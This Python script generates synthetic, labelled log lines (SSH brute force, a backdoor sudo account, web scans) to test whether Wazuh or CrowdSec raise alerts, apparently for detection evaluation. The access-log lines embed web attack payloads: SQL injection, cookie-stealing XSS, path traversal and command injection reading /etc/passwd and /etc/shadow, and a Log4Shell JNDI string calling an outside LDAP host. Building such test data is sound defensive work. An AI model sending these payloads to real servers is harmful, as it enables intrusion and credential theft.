#!/usr/bin/env python3
"""Write the activity that a security product turns into alerts, one file per labelled step.

    python scripts/product_inputs.py wazuh <dir>
    python scripts/product_inputs.py crowdsec <dir>

Each step is a log file in ``<dir>/logs/`` with current timestamps (syslog lines for sshd, sudo and
useradd; access logs in the combined format), and one line of ``<dir>/timeline.jsonl``: the step,
its labels and ``match``, the fields by which the product's alert names the step. For Wazuh that is
the log file (``location``); for CrowdSec the source address, one per step.

Run it after the product is watching the files (Wazuh only reads lines written after it starts):
``--create`` writes empty files first, a second call fills them.

Everything is invented: documentation addresses (RFC 5737), example names, no real host or account.
"""

from __future__ import annotations

import argparse
import json
import random
from collections.abc import Callable
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

HOST = "web01"
SERVER = "192.0.2.10"
rng = random.Random(7)


def _syslog(when: datetime, program: str, pid: int, text: str) -> str:
    return f"{when:%b} {when.day:>2} {when:%H:%M:%S} {HOST} {program}[{pid}]: {text}"


def _access(when: datetime, ip: str, method: str, path: str, status: int, agent: str, size: int = 512) -> str:
    stamp = when.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'


BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"


def ssh_bruteforce(start: datetime, ip: str) -> list[str]:
    lines, users = [], ["admin", "root", "test", "oracle", "ubuntu", "postgres", "git", "guest"]
    for n in range(24):
        user = users[n % len(users)]
        when = start + timedelta(seconds=n * 2)
        port = rng.randint(30000, 60000)
        invalid = "" if user == "root" else "invalid user "
        lines.append(_syslog(when, "sshd", 4100 + n, f"Failed password for {invalid}{user} from {ip} port {port} ssh2"))
    return lines


def ssh_success_after_failures(start: datetime, ip: str) -> list[str]:
    lines = [
        _syslog(start + timedelta(seconds=n), "sshd", 5200 + n, f"Failed password for deploy from {ip} port {41000 + n} ssh2")
        for n in range(6)
    ]
    lines.append(_syslog(start + timedelta(seconds=8), "sshd", 5210, f"Accepted password for deploy from {ip} port 41010 ssh2"))
    lines.append(
        _syslog(
            start + timedelta(seconds=8),
            "sshd",
            5210,
            "pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)",
        )
    )
    return lines


def privilege_and_persistence(start: datetime, ip: str) -> list[str]:
    return [
        _syslog(start, "sudo", 5301, "   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"),
        _syslog(start + timedelta(seconds=5), "useradd", 5302, "new group: name=svc-backup, GID=1002"),
        _syslog(
            start + timedelta(seconds=5),
            "useradd",
            5302,
            "new user: name=svc-backup, UID=1002, GID=1002, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0",
        ),
        _syslog(start + timedelta(seconds=9), "usermod", 5303, "add 'svc-backup' to group 'sudo'"),
        _syslog(start + timedelta(seconds=9), "usermod", 5303, "add 'svc-backup' to shadow group 'sudo'"),
    ]


def ssh_normal(start: datetime, ip: str) -> list[str]:
    return [
        _syslog(
            start,
            "sshd",
            5401,
            f"Accepted publickey for alice from {ip} port 52000 ssh2: ED25519 SHA256:exampleexampleexampleexampleexample",
        ),
        _syslog(start, "sshd", 5401, "pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)"),
        _syslog(start + timedelta(minutes=5), "sshd", 5401, "pam_unix(sshd:session): session closed for user alice"),
    ]


def web_attacks(start: datetime, ip: str) -> list[str]:
    paths = [
        ("GET", "/products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", 500),
        ("GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200),
        ("GET", "/download.php?file=../../../../etc/passwd", 403),
        ("GET", "/cgi-bin/test.cgi?cmd=;cat%20/etc/shadow", 404),
        ("POST", "/index.php?page=php://input", 403),
        ("GET", "/products.php?id=1%20AND%20SLEEP(5)", 500),
    ]
    return [
        _access(start + timedelta(seconds=i), ip, m, p, s, "sqlmap/1.8.11#stable (https://sqlmap.org)")
        for i, (m, p, s) in enumerate(paths)
    ]


def web_scan(start: datetime, ip: str) -> list[str]:
    probes = [
        "/admin/",
        "/wp-login.php",
        "/phpmyadmin/",
        "/.env",
        "/.git/config",
        "/backup.zip",
        "/config.php.bak",
        "/server-status",
        "/manager/html",
        "/actuator/env",
        "/.aws/credentials",
        "/debug/pprof/",
        "/old/",
        "/test.php",
        "/info.php",
        "/console",
        "/solr/admin/",
        "/jenkins/script",
        "/.DS_Store",
        "/db.sql",
        "/api/v1/users",
        "/xmlrpc.php",
        "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/.htpasswd",
    ]
    agent = "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
    return [_access(start + timedelta(milliseconds=300 * i), ip, "GET", p, 404, agent, 196) for i, p in enumerate(probes)]


def web_log4shell(start: datetime, ip: str) -> list[str]:
    payload = "${jndi:ldap://203.0.113.99:1389/Exploit}"
    return [
        _access(start, ip, "GET", "/", 200, payload),
        _access(
            start + timedelta(seconds=1), ip, "GET", "/?x=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.99%3A1389%2Fa%7D", 200, BROWSER
        ),
    ]


def web_sensitive_files(start: datetime, ip: str) -> list[str]:
    files = ["/.env", "/.git/config", "/.git/HEAD", "/wp-config.php.bak", "/.aws/credentials", "/id_rsa", "/.ssh/id_rsa"]
    return [_access(start + timedelta(seconds=i), ip, "GET", f, 404, BROWSER, 153) for i, f in enumerate(files)]


def web_normal(start: datetime, ip: str) -> list[str]:
    pages = ["/", "/css/site.css", "/js/app.js", "/products.php?id=12", "/about", "/contact", "/favicon.ico"]
    return [_access(start + timedelta(seconds=3 * i), ip, "GET", p, 200, BROWSER, 2048) for i, p in enumerate(pages)]


Generator = Callable[[datetime, str], list[str]]
# name, generator, file kind, source address, labels
STEPS: dict[str, list[tuple[str, Generator, str, str, dict[str, Any]]]] = {
    "wazuh": [
        (
            "ssh-bruteforce",
            ssh_bruteforce,
            "auth",
            "198.51.100.66",
            {"truth": "malicious", "technique": "T1110.001", "tactic": "credential-access"},
        ),
        (
            "ssh-login-after-failures",
            ssh_success_after_failures,
            "auth",
            "198.51.100.67",
            {"truth": "malicious", "technique": "T1078", "tactic": "initial-access"},
        ),
        (
            "privilege-and-persistence",
            privilege_and_persistence,
            "auth",
            "",
            {"truth": "malicious", "technique": "T1136.001", "tactic": "persistence"},
        ),
        ("ssh-normal", ssh_normal, "auth", "192.0.2.20", {"truth": "benign", "kind": "authentication"}),
        (
            "web-attacks",
            web_attacks,
            "access",
            "198.51.100.70",
            {"truth": "malicious", "technique": "T1190", "tactic": "initial-access"},
        ),
        (
            "web-scan",
            web_scan,
            "access",
            "198.51.100.71",
            {"truth": "malicious", "technique": "T1595.003", "tactic": "reconnaissance"},
        ),
        ("web-normal", web_normal, "access", "192.0.2.21", {"truth": "benign"}),
    ],
    "crowdsec": [
        (
            "ssh-bruteforce",
            ssh_bruteforce,
            "auth",
            "198.51.100.66",
            {"truth": "malicious", "technique": "T1110.001", "tactic": "credential-access"},
        ),
        (
            "web-scan",
            web_scan,
            "access",
            "198.51.100.71",
            {"truth": "malicious", "technique": "T1595.003", "tactic": "reconnaissance"},
        ),
        (
            "web-sensitive-files",
            web_sensitive_files,
            "access",
            "198.51.100.72",
            {"truth": "malicious", "technique": "T1083", "tactic": "discovery"},
        ),
        (
            "web-log4shell",
            web_log4shell,
            "access",
            "198.51.100.73",
            {"truth": "malicious", "technique": "T1190", "tactic": "initial-access"},
        ),
        (
            "web-attacks",
            web_attacks,
            "access",
            "198.51.100.70",
            {"truth": "malicious", "technique": "T1190", "tactic": "initial-access"},
        ),
        ("web-normal", web_normal, "access", "192.0.2.21", {"truth": "benign"}),
    ],
}


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("product", choices=sorted(STEPS))
    parser.add_argument("out")
    parser.add_argument("--create", action="store_true", help="only create the empty log files")
    parser.add_argument("--log-dir", default="/logs", help="where the product sees the logs (Wazuh location)")
    args = parser.parse_args()
    out = Path(args.out)
    logs = out / "logs"
    logs.mkdir(parents=True, exist_ok=True)
    steps = STEPS[args.product]
    if args.create:
        for name, *_ in steps:
            (logs / f"{name}.log").touch()
        return
    # one minute per step, ending now: no line lies in the future when the product reads it
    start = datetime.now(UTC).replace(microsecond=0) - timedelta(minutes=len(steps) + 1)
    with (out / "timeline.jsonl").open("w", encoding="utf-8") as timeline:
        for i, (name, generate, kind, ip, labels) in enumerate(steps):
            lines = generate(start + timedelta(seconds=60 * i), ip)
            with (logs / f"{name}.log").open("a", encoding="utf-8") as log:
                log.write("\n".join(lines) + "\n")
            match = {"location": f"{args.log_dir}/{name}.log"} if args.product == "wazuh" else {"source.ip": ip}
            entry = {"step": name, "file": f"{name}.log", "log": kind, "labels": {"kind": "detection", **labels}, "match": match}
            timeline.write(json.dumps(entry) + "\n")
            print(f"{name}: {len(lines)} lines")


if __name__ == "__main__":
    main()
